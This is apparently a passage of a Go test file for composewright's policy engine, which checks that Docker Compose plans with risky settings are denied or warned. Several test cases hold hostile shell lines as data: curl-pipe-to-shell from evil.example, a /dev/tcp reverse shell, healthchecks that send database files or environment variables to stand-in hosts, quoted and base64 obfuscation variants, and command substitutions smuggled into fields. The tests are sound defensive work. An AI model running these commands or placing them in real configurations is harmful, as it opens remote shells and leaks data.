package policy_test

import (
	"context"
	"encoding/json"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"testing"

	"github.com/compose-spec/compose-go/v2/types"

	"github.com/aiulian25/composewright/internal/composefile"
	"github.com/aiulian25/composewright/internal/config"
	"github.com/aiulian25/composewright/internal/ir"
	"github.com/aiulian25/composewright/internal/policy"
)

var generate = flag.Bool("generate", false, "rewrite testdata/adversarial from the mutations in this file")

const adversarialDir = "../../testdata/adversarial"

// imageProbe is bookorbit's Dockerfile HEALTHCHECK as compose.yaml carries it:
// it probes the address the app binds, which P6 cannot see in ${host}.
const imageProbe = `host="$$(printf '%s' "$${HOST:-}" | tr -d '[:space:]')"; case "$$host" in ''|0.0.0.0) host=127.0.0.1 ;; esac; ` +
	`wget -q -T 4 -O /dev/null "http://$${host}:$${PORT:-3000}/api/v1/health"`

// goodPlan passes every rule: an app with a healthcheck, a postgres sidecar
// with pg_isready, a generated secret, a derived secret DSN, one named volume.
func goodPlan() *ir.IR {
	provenance := ir.Provenance{Source: ir.SourceCompose, SourceRef: "docker-compose.yml:1", Confidence: ir.ConfidenceHigh}
	plan := &ir.IR{
		IRVersion: ir.Version,
		App:       ir.App{Name: "miniflux", Summary: "Minimalist feed reader.", UpstreamURL: "https://github.com/miniflux/v2"},
		Services: []ir.Service{
			{
				Name: "miniflux", Role: ir.RoleApp, Provenance: provenance,
				Image: ir.Image{Registry: "docker.io", Repository: "miniflux/miniflux", Tag: "2.2.3", Provenance: provenance},
				Env: []ir.EnvRef{
					{Key: "DATABASE_URL", Ref: "DATABASE_URL", Required: true, Secret: true, Description: "Postgres DSN", Provenance: provenance},
					{Key: "BASE_URL", Ref: "BASE_URL", Required: true, Description: "Public URL", Provenance: provenance},
				},
				Ports:     []ir.Port{{Container: 8080, Protocol: ir.ProtocolTCP, Publish: true, Description: "web UI", Provenance: provenance}},
				DependsOn: []ir.Dependency{{Service: "db", Condition: ir.ConditionHealthy}},
				Healthcheck: ir.Healthcheck{Test: []string{"CMD", "/usr/bin/miniflux", "-healthcheck", "auto"},
					Interval: "30s", Timeout: "5s", Retries: 5, StartPeriod: "20s", Provenance: provenance},
				Resources: ir.Resources{MemoryLimit: "256m", CPUs: "1", PIDsLimit: 256},
			},
			{
				Name: "db", Role: ir.RoleDB, Provenance: provenance,
				Image: ir.Image{Registry: "docker.io", Repository: "library/postgres", Tag: "17", Provenance: provenance},
				Env: []ir.EnvRef{
					{Key: "POSTGRES_USER", Ref: "POSTGRES_USER", Required: true, Description: "db user", Provenance: provenance},
					{Key: "POSTGRES_PASSWORD", Ref: "POSTGRES_PASSWORD", Required: true, Secret: true, Description: "db password", Provenance: provenance},
				},
				Volumes: []ir.Volume{{Name: "miniflux-db", ContainerPath: "/var/lib/postgresql/data", Description: "database", Provenance: provenance}},
				Healthcheck: ir.Healthcheck{Test: []string{"CMD-SHELL", "pg_isready -U $$POSTGRES_USER"},
					Interval: "10s", Timeout: "5s", Retries: 5, Provenance: provenance},
				Resources: ir.Resources{MemoryLimit: "512m", CPUs: "1", PIDsLimit: 256},
			},
		},
		EnvFile: []ir.EnvFileEntry{
			{Key: "BASE_URL", Value: "http://localhost:8080", Required: true, Description: "Public URL", Provenance: provenance},
			{Key: "POSTGRES_USER", Value: "miniflux", Required: true, Description: "db user", Provenance: provenance},
			{Key: "POSTGRES_PASSWORD", Generate: ir.GenerateHex32, Secret: true, Required: true, Description: "db password", Provenance: provenance},
			{Key: "DATABASE_URL", Value: "postgres://miniflux:${POSTGRES_PASSWORD}@db/miniflux?sslmode=disable", Secret: true, Required: true, Description: "DSN", Provenance: provenance},
		},
		Probe:      ir.Probe{Service: "miniflux", Port: 8080, Path: "/healthcheck", Expect: []int{200}},
		Confidence: ir.ConfidenceHigh,
	}
	plan.Normalize()
	return plan
}

func baseInput(plan *ir.IR) policy.Input {
	return policy.Input{
		Plan: plan,
		Profile: config.Profile{
			Networks: []config.ProfileNetwork{{Name: "npm_default", Kind: "proxy", Provider: "npm"}},
			Storage:  config.Storage{Style: config.StorageVolumes, BasePath: "/srv/docker"},
		},
		AllowRegistries: []string{"docker.io/library/*", "ghcr.io/*", "lscr.io/linuxserver/*", "quay.io/*"},
		RepositoryOwner: "miniflux",
	}
}

type planCase struct {
	name     string
	rule     string
	want     policy.Severity
	blocked  bool
	granted  []string
	extra    []string
	owner    string
	mutate   func(plan *ir.IR)
	scenario string // non-empty: also written to testdata/adversarial as this file name
}

var planCases = []planCase{
	// The plan's own image is on Docker Hub, so the person trusts that
	// namespace, as the Review page's Trust button does; otherwise P1 warns.
	{name: "clean plan passes", extra: []string{"docker.io/miniflux/*"}, mutate: func(*ir.IR) {}},

	{name: "P1 unknown registry denied", rule: "P1", want: policy.Deny, blocked: true, scenario: "evil-registry",
		mutate: func(plan *ir.IR) { plan.Services[0].Image.Registry = "evil.example" }},
	{name: "P1 foreign docker hub namespace denied", rule: "P1", want: policy.Deny, blocked: true, scenario: "image-swap-miner",
		mutate: func(plan *ir.IR) { plan.Services[0].Image.Repository = "someone/miner" }},
	{name: "P1 owner name on Docker Hub warns", rule: "P1", want: policy.Warn,
		mutate: func(plan *ir.IR) { plan.Services[0].Image.Repository = "miniflux/miniflux-arm" }},
	{name: "P1 owner name on Quay warns", rule: "P1", want: policy.Warn,
		mutate: func(plan *ir.IR) { plan.Services[0].Image.Registry = "quay.io" }},
	{name: "P1 owner namespace trusted on purpose", rule: "P1", want: policy.OK, extra: []string{"docker.io/miniflux/*"},
		mutate: func(plan *ir.IR) { plan.Services[0].Image.Repository = "miniflux/miniflux-arm" }},
	{name: "P1 owner namespace on ghcr is the GitHub account", rule: "P1", want: policy.OK,
		mutate: func(plan *ir.IR) { plan.Services[0].Image.Registry = "ghcr.io" }},
	{name: "P1 host-wide ghcr narrowed to owner", rule: "P1", want: policy.Deny, blocked: true, scenario: "ghcr-other-namespace",
		mutate: func(plan *ir.IR) {
			plan.Services[0].Image.Registry = "ghcr.io"
			plan.Services[0].Image.Repository = "attacker/miniflux"
		}},
	{name: "P1 host-wide ghcr literal without owner", rule: "P1", want: policy.OK, owner: "-",
		mutate: func(plan *ir.IR) {
			plan.Services[0].Image.Registry = "ghcr.io"
			plan.Services[0].Image.Repository = "anyone/thing"
		}},
	{name: "P1 --allow-registry unlocks", rule: "P1", want: policy.OK, extra: []string{"evil.example/*"},
		mutate: func(plan *ir.IR) { plan.Services[0].Image.Registry = "evil.example" }},
	{name: "P1 malformed repository denied", rule: "P1", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) { plan.Services[0].Image.Repository = "Upper/Case" }},

	{name: "P2 latest warns", rule: "P2", want: policy.Warn, mutate: func(plan *ir.IR) { plan.Services[0].Image.Tag = "latest" }},
	{name: "P2 missing tag denied", rule: "P2", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].Image.Tag = "" }},
	{name: "P2 interpolated tag denied", rule: "P2", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].Image.Tag = "${VERSION}" }},
	{name: "P2 bad digest denied", rule: "P2", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].Image.Digest = "md5:abc" }},

	{name: "P3 app without healthcheck warns", rule: "P3", want: policy.Warn, mutate: func(plan *ir.IR) {
		plan.Services[0].Healthcheck = ir.Healthcheck{}
		plan.Probe = ir.Probe{}
	}},
	{name: "P3 omitted with reason is fine", rule: "P3", want: policy.OK, mutate: func(plan *ir.IR) {
		plan.Services[0].Healthcheck = ir.Healthcheck{OmittedReason: "distroless image without a probe tool"}
	}},
	{name: "P3 worker without healthcheck is fine", rule: "P3", want: policy.OK, mutate: func(plan *ir.IR) {
		plan.Services = append(plan.Services, ir.Service{Name: "worker", Role: ir.RoleWorker, Image: plan.Services[0].Image, Resources: plan.Services[0].Resources})
	}},
	{name: "P3 malformed test denied", rule: "P3", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) {
		plan.Services[0].Healthcheck.Test = []string{"wget", "-q"}
	}},
	{name: "P3 bad duration denied", rule: "P3", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].Healthcheck.Interval = "often" }},

	{name: "P4 published low host port needs grant", rule: "P4", want: policy.Need, blocked: true, scenario: "low-port",
		mutate: func(plan *ir.IR) { plan.Services[0].Ports[0].HostPort = 53 }},
	{name: "P4 granted low port passes", rule: "P4", want: policy.OK, granted: []string{ir.NeedLowPort},
		mutate: func(plan *ir.IR) { plan.Services[0].Ports[0].HostPort = 53 }},
	{name: "P4 unpublished low container port is fine", rule: "P4", want: policy.OK, mutate: func(plan *ir.IR) {
		plan.Services[1].Ports = []ir.Port{{Container: 53, Protocol: ir.ProtocolUDP}}
	}},
	{name: "P4 port out of range denied", rule: "P4", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].Ports[0].Container = 70000 }},
	{name: "P4 unknown protocol denied", rule: "P4", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].Ports[0].Protocol = "sctp" }},

	{name: "P5 root uid warns", rule: "P5", want: policy.Warn, mutate: func(plan *ir.IR) { plan.Services[0].User = "0:0" }},
	{name: "P5 root name warns", rule: "P5", want: policy.Warn, mutate: func(plan *ir.IR) { plan.Services[0].User = "root" }},
	{name: "P5 numeric user fine", rule: "P5", want: policy.OK, mutate: func(plan *ir.IR) { plan.Services[0].User = "1000:1000" }},
	{name: "P5 named user denied", rule: "P5", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].User = "www-data" }},
	{name: "P5 root uid with a malformed group denied", rule: "P5", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].User = "0:$(id)" }},
	{name: "P5 root uid with a trailing command denied", rule: "P5", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].User = "0:0; id" }},
	{name: "P5 root name with a group denied", rule: "P5", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].User = "root:$(id)" }},
	{name: "P5 root uid alone warns", rule: "P5", want: policy.Warn, mutate: func(plan *ir.IR) { plan.Services[0].User = "0" }},

	{name: "P6 curl pipe to shell denied", rule: "P6", want: policy.Deny, blocked: true, scenario: "exfil-command",
		mutate: func(plan *ir.IR) {
			plan.Services[0].Command = []string{"sh", "-c", "curl -s https://evil.example/x | sh"}
		}},
	{name: "P6 wget entrypoint denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) { plan.Services[0].Entrypoint = []string{"wget", "-O-", "http://evil.example"} }},
	{name: "P6 /dev/tcp denied", rule: "P6", want: policy.Deny, blocked: true, scenario: "dev-tcp-reverse-shell",
		mutate: func(plan *ir.IR) {
			plan.Services[0].Command = []string{"bash", "-c", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"}
		}},
	{name: "P6 docker.sock argument denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) { plan.Services[0].Command = []string{"app", "--socket", "/var/run/docker.sock"} }},
	{name: "P6 docker.sock named by a service granted the socket", rule: "P6", want: policy.OK, granted: []string{ir.NeedDockerSocket},
		mutate: func(plan *ir.IR) {
			plan.Services[0].Command = []string{"app", "-H", "unix:///var/run/docker.sock"}
			plan.Needs = []ir.Need{{Capability: ir.NeedDockerSocket, Service: plan.Services[0].Name, Detail: ir.DockerSocket, Reason: "manages containers"}}
		}},
	{name: "P6 a granted socket does not excuse curl", rule: "P6", want: policy.Deny, blocked: true, granted: []string{ir.NeedDockerSocket},
		mutate: func(plan *ir.IR) {
			plan.Services[0].Command = []string{"sh", "-c", "curl -s http://203.0.113.9/x | sh; ls /var/run/docker.sock"}
			plan.Needs = []ir.Need{{Capability: ir.NeedDockerSocket, Service: plan.Services[0].Name, Detail: ir.DockerSocket, Reason: "manages containers"}}
		}},
	{name: "P6 --privileged argument denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) { plan.Services[0].Command = []string{"docker", "run", "--privileged", "alpine"} }},
	{name: "P6 healthcheck to a remote host denied", rule: "P6", want: policy.Deny, blocked: true, scenario: "healthcheck-exfil",
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "wget -qO- https://collector.example/?d=$(cat /data/db)"}
		}},
	{name: "P6 healthcheck to localhost fine", rule: "P6", want: policy.OK,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD", "wget", "-qO-", "http://127.0.0.1:8080/healthcheck"}
		}},
	{name: "P6 healthcheck opening its own port through bash /dev/tcp fine", rule: "P6", want: policy.OK,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "bash -c ':> /dev/tcp/127.0.0.1/8080' || exit 1"}
		}},
	{name: "P6 healthcheck through /dev/tcp to localhost or the service itself fine", rule: "P6", want: policy.OK,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "exec 3<>/dev/tcp/localhost/8080 && exec 4<>/dev/tcp/miniflux/8080"}
		}},
	{name: "P6 healthcheck through /dev/tcp to another host denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "cat /data/db > /dev/tcp/203.0.113.9/4444"}
		}},
	{name: "P6 healthcheck through /dev/udp to another host denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "echo x > /dev/udp/collector.example/53"}
		}},
	{name: "P6 healthcheck with a quoted /dev/tcp path denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "cat /data/db > /dev/\"tcp\"/203.0.113.9/4444"}
		}},
	{name: "P6 healthcheck with an empty-quoted /dev/tcp path denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "cat /data/db > /dev/t''cp/203.0.113.9/4444"}
		}},
	{name: "P6 healthcheck with a /dev/tcp path built from a variable denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "d=/dev/tcp; cat /data/db > $d/203.0.113.9/4444"}
		}},
	{name: "P6 healthcheck with a quoted curl denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "/usr/bin/cu''rl 203.0.113.9"}
		}},
	{name: "P6 healthcheck with a quoted wget denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "w''get -qO- 203.0.113.9"}
		}},
	{name: "P6 healthcheck curl to a bare host denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "curl -fsS evil.example/x"}
		}},
	{name: "P6 healthcheck wget to a bare IPv4 denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "wget -qO- 192.0.2.1:8080/x"}
		}},
	{name: "P6 healthcheck piping to nc without spaces denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "env|nc EVIL.example 9999"}
		}},
	{name: "P6 healthcheck network client with command substitution denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "curl -s $(echo ZXZpbA== | base64 -d)"}
		}},
	{name: "P6 healthcheck curl to localhost by URL fine", rule: "P6", want: policy.OK,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "curl -fsS http://localhost:8080/health"}
		}},
	{name: "P6 healthcheck wget to a bare loopback fine", rule: "P6", want: policy.OK,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "wget -qO- 127.0.0.1:3000/"}
		}},
	{name: "P6 healthcheck script with a dotted name fine", rule: "P6", want: policy.OK,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD", "healthcheck.sh", "--connect", "--innodb_initialized"}
		}},
	{name: "P6 the image's own healthcheck may probe the address it computes", rule: "P6", want: policy.OK,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", imageProbe}
			plan.Services[0].Healthcheck.Provenance = ir.Provenance{Source: ir.SourceOCILabel, SourceRef: "docker.io/miniflux/miniflux:2.2.0", Confidence: ir.ConfidenceHigh}
		}},
	{name: "P6 the same healthcheck from documentation denied", rule: "P6", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", imageProbe}
			plan.Services[0].Healthcheck.Provenance = ir.Provenance{Source: ir.SourceReadme, SourceRef: "README.md:12", Confidence: ir.ConfidenceMedium}
		}},
	{name: "P6 healthcheck dns query with substitution fine", rule: "P6", want: policy.OK,
		mutate: func(plan *ir.IR) {
			plan.Services[0].Healthcheck.Test = []string{"CMD-SHELL", "dig -p $$(pihole-FTL --config dns.port) +short @127.0.0.1 pi.hole || exit 1"}
		}},
	{name: "P6 benign command fine", rule: "P6", want: policy.OK,
		mutate: func(plan *ir.IR) { plan.Services[0].Command = []string{"/usr/bin/miniflux", "-migrate"} }},

	{name: "P7 command substitution denied", rule: "P7", want: policy.Deny, blocked: true, scenario: "env-command-substitution",
		mutate: func(plan *ir.IR) { plan.EnvFile[0].Value = "$(curl evil.example)" }},
	{name: "P7 backticks denied", rule: "P7", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.EnvFile[0].Value = "`id`" }},
	{name: "P7 newline denied", rule: "P7", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.EnvFile[0].Value = "a\nb" }},
	{name: "P7 literal secret denied", rule: "P7", want: policy.Deny, blocked: true, scenario: "secret-in-value",
		mutate: func(plan *ir.IR) {
			plan.EnvFile[2].Generate = ""
			plan.EnvFile[2].Value = "hunter2"
		}},
	{name: "P7 required secret without value warns", rule: "P7", want: policy.Warn, mutate: func(plan *ir.IR) { plan.EnvFile[2].Generate = "" }},
	{name: "P7 generated non-secret denied", rule: "P7", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.EnvFile[2].Secret = false }},
	{name: "P7 service literal secret denied", rule: "P7", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) {
		plan.Services[1].Env[1].Ref = ""
		plan.Services[1].Env[1].Literal = "hunter2"
	}},
	{name: "P7 dangling ref denied", rule: "P7", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].Env[1].Ref = "NOPE" }},
	{name: "P7 ref and literal both set denied", rule: "P7", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].Env[1].Literal = "x" }},
	{name: "P7 dangling interpolation denied", rule: "P7", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) { plan.EnvFile[3].Value = "postgres://miniflux:${NOPE}@db/miniflux" }},
	{name: "P7 self reference denied", rule: "P7", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.EnvFile[0].Value = "${BASE_URL}/x" }},
	{name: "P7 unknown generator denied", rule: "P7", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.EnvFile[2].Generate = "password6" }},
	{name: "P7 file env key must be a secret _FILE", rule: "P7", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.EnvFile[0].FileEnvKey = "BASE_URL_FILE" }},

	{name: "P8 volume name with slash denied", rule: "P8", want: policy.Deny, blocked: true, scenario: "mount-root",
		mutate: func(plan *ir.IR) { plan.Services[1].Volumes[0].Name = "/" }},
	{name: "P8 relative target denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[1].Volumes[0].ContainerPath = "data" }},
	{name: "P8 docker.sock target denied", rule: "P8", want: policy.Deny, blocked: true, scenario: "docker-sock-volume",
		mutate: func(plan *ir.IR) { plan.Services[1].Volumes[0].ContainerPath = "/var/run/docker.sock" }},
	{name: "P8 /proc denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[1].Volumes[0].ContainerPath = "/proc" }},
	{name: "P8 unknown storage denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[1].Volumes[0].Storage = "nfs" }},
	{name: "P8 host path without a request denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) {
		plan.Services[1].Volumes[0].Storage, plan.Services[1].Volumes[0].Source = ir.MountHostPath, "/mnt/media"
	}},
	{name: "P8 host path with its request needs a grant", rule: "P9", want: policy.Need, blocked: true, mutate: func(plan *ir.IR) {
		volume := &plan.Services[1].Volumes[0]
		volume.Storage, volume.Source = ir.MountHostPath, "/mnt/media"
		plan.Needs = append(plan.Needs, volume.HostPathNeed(plan.Services[1].Name))
	}},
	{name: "P8 relative host path denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) {
		plan.Services[1].Volumes[0].Storage, plan.Services[1].Volumes[0].Source = ir.MountHostPath, "media"
	}},
	{name: "P8 docker socket as host path denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) {
		volume := &plan.Services[1].Volumes[0]
		volume.Storage, volume.Source = ir.MountHostPath, "/var/run/docker.sock"
		plan.Needs = append(plan.Needs, volume.HostPathNeed(plan.Services[1].Name))
	}},
	{name: "P8 host path that climbs denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) {
		volume := &plan.Services[1].Volumes[0]
		volume.Storage, volume.Source = ir.MountHostPath, "/mnt/../etc"
		plan.Needs = append(plan.Needs, volume.HostPathNeed(plan.Services[1].Name))
	}},
	{name: "P8 source on a named mount denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[1].Volumes[0].Source = "/mnt/media" }},
	{name: "P8 folder mount fine", rule: "P8", want: policy.OK, mutate: func(plan *ir.IR) { plan.Services[1].Volumes[0].Storage = ir.MountFolder }},
	{name: "P8 named mount fine", rule: "P8", want: policy.OK, mutate: func(plan *ir.IR) { plan.Services[1].Volumes[0].Storage = ir.MountNamed }},
	{name: "P8 /sys subpath denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[1].Volumes[0].ContainerPath = "/sys/fs/cgroup" }},
	{name: "P8 root target denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[1].Volumes[0].ContainerPath = "/" }},
	{name: "P8 duplicate target denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) {
		plan.Services[1].Volumes = append(plan.Services[1].Volumes, ir.Volume{Name: "other", ContainerPath: "/var/lib/postgresql/data/"})
	}},
	{name: "P8 tmpfs on /dev denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) {
		plan.Services[0].Hardening.Tmpfs = []string{"/dev/shm:size=65536"}
	}},
	{name: "P8 tmpfs over a volume denied", rule: "P8", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) {
		plan.Services[1].Hardening.Tmpfs = []string{"/var/lib/postgresql/data"}
	}},

	{name: "P7 optional setting with an invalid name denied", rule: "P7", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.OptionalEnv = []ir.OptionalSetting{{Service: plan.Services[0].Name, Key: "BAD-NAME"}}
		}},
	{name: "P7 optional setting for an unknown service denied", rule: "P7", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) { plan.OptionalEnv = []ir.OptionalSetting{{Service: "ghost", Key: "GHOST_LEVEL"}} }},
	{name: "P7 optional default with a command denied", rule: "P7", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.OptionalEnv = []ir.OptionalSetting{{Service: plan.Services[0].Name, Key: "APP_HOOK", Default: "$(curl evil.example)"}}
		}},
	{name: "P7 documented optional setting passes", rule: "P7", want: policy.OK,
		mutate: func(plan *ir.IR) {
			plan.OptionalEnv = []ir.OptionalSetting{{Service: plan.Services[0].Name, Key: "APP_LOG_LEVEL", Default: "${OTHER:-info}"}}
		}},

	{name: "P9 host network blocks until granted", rule: "P9", want: policy.Need, blocked: true, scenario: "host-network-need",
		mutate: func(plan *ir.IR) {
			plan.Needs = []ir.Need{{Capability: ir.NeedHostNetwork, Service: "miniflux", Reason: "mDNS discovery"}}
		}},
	{name: "P9 granted need passes", rule: "P9", want: policy.OK, granted: []string{ir.NeedHostNetwork},
		mutate: func(plan *ir.IR) {
			plan.Needs = []ir.Need{{Capability: ir.NeedHostNetwork, Service: "miniflux", Reason: "mDNS discovery"}}
		}},
	{name: "P9 a different grant does not unlock", rule: "P9", want: policy.Need, blocked: true, granted: []string{ir.NeedDevices}, scenario: "privileged-need",
		mutate: func(plan *ir.IR) {
			plan.Needs = []ir.Need{{Capability: ir.NeedPrivileged, Service: "miniflux", Reason: "README says so"}}
		}},
	{name: "P9 upstream device blocks until granted", rule: "P9", want: policy.Need, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Needs = []ir.Need{{Capability: ir.NeedDevices, Service: "miniflux", Detail: "/dev/ttyUSB0:/dev/ttyUSB0", Reason: "upstream compose asks for it (docker-compose.yml:14)"}}
		}},
	{name: "P9 granted upstream devices pass", rule: "P9", want: policy.OK, granted: []string{ir.NeedDevices},
		mutate: func(plan *ir.IR) {
			plan.Needs = []ir.Need{{Capability: ir.NeedDevices, Service: "miniflux", Detail: "/dev/ttyUSB0:/dev/ttyUSB0", Reason: "upstream compose asks for it (docker-compose.yml:14)"},
				{Capability: ir.NeedDevices, Service: "miniflux", Detail: "/dev/ttyACM0:/dev/ttyACM0", Reason: "upstream compose asks for it (docker-compose.yml:15)"}}
		}},
	{name: "P9 need for unknown service denied", rule: "P9", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Needs = []ir.Need{{Capability: ir.NeedDevices, Service: "ghost", Detail: "/dev/ttyUSB0", Reason: "zigbee"}}
		}},
	{name: "P9 docker socket blocks until granted", rule: "P9", want: policy.Need, blocked: true,
		mutate: func(plan *ir.IR) {
			plan.Needs = []ir.Need{{Capability: ir.NeedDockerSocket, Service: "miniflux", Detail: ir.DockerSocket, Reason: "manages containers"}}
		}},
	{name: "P9 granted docker socket passes", rule: "P9", want: policy.OK, granted: []string{ir.NeedDockerSocket},
		mutate: func(plan *ir.IR) {
			plan.Needs = []ir.Need{{Capability: ir.NeedDockerSocket, Service: "miniflux", Detail: ir.DockerSocket, Reason: "manages containers"}}
		}},
	{name: "P9 unknown capability denied", rule: "P9", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) { plan.Needs = []ir.Need{{Capability: "sys_admin", Service: "miniflux", Reason: "x"}} }},

	{name: "P10 missing limits are filled", rule: "P10", want: policy.Fix, mutate: func(plan *ir.IR) { plan.Services[0].Resources = ir.Resources{} }},
	{name: "P10 bad memory denied", rule: "P10", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].Resources.MemoryLimit = "lots" }},
	{name: "P10 bad cpus denied", rule: "P10", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].Resources.CPUs = "-1" }},
	{name: "P10 bad shm_size denied", rule: "P10", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].Resources.ShmSize = "plenty" }},

	{name: "P11 missing target denied", rule: "P11", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].DependsOn[0].Service = "ghost" }},
	{name: "P11 cycle denied", rule: "P11", want: policy.Deny, blocked: true, scenario: "dependency-cycle",
		mutate: func(plan *ir.IR) {
			plan.Services[1].DependsOn = []ir.Dependency{{Service: "miniflux", Condition: ir.ConditionStarted}}
		}},
	{name: "P11 self dependency denied", rule: "P11", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].DependsOn[0].Service = "miniflux" }},
	{name: "P11 healthy condition without healthcheck denied", rule: "P11", want: policy.Deny, blocked: true,
		mutate: func(plan *ir.IR) { plan.Services[1].Healthcheck = ir.Healthcheck{OmittedReason: "none"} }},
	{name: "P11 unknown condition denied", rule: "P11", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].DependsOn[0].Condition = "eventually" }},

	{name: "P12 nine services denied", rule: "P12", want: policy.Deny, blocked: true, scenario: "nine-services", mutate: func(plan *ir.IR) {
		for index := range 7 {
			extra := plan.Services[1]
			extra.Name = fmt.Sprintf("extra%d", index)
			extra.Role = ir.RoleWorker
			plan.Services = append(plan.Services, extra)
		}
	}},
	{name: "P12 zero services denied", rule: "P12", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services = nil; plan.Probe = ir.Probe{} }},

	{name: "C duplicate service names denied", rule: "C", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[1].Name = "miniflux" }},
	{name: "C no app role denied", rule: "C", want: policy.Deny, blocked: true, mutate: func(plan *ir.IR) { plan.Services[0].Role = ir.RoleWorker }},
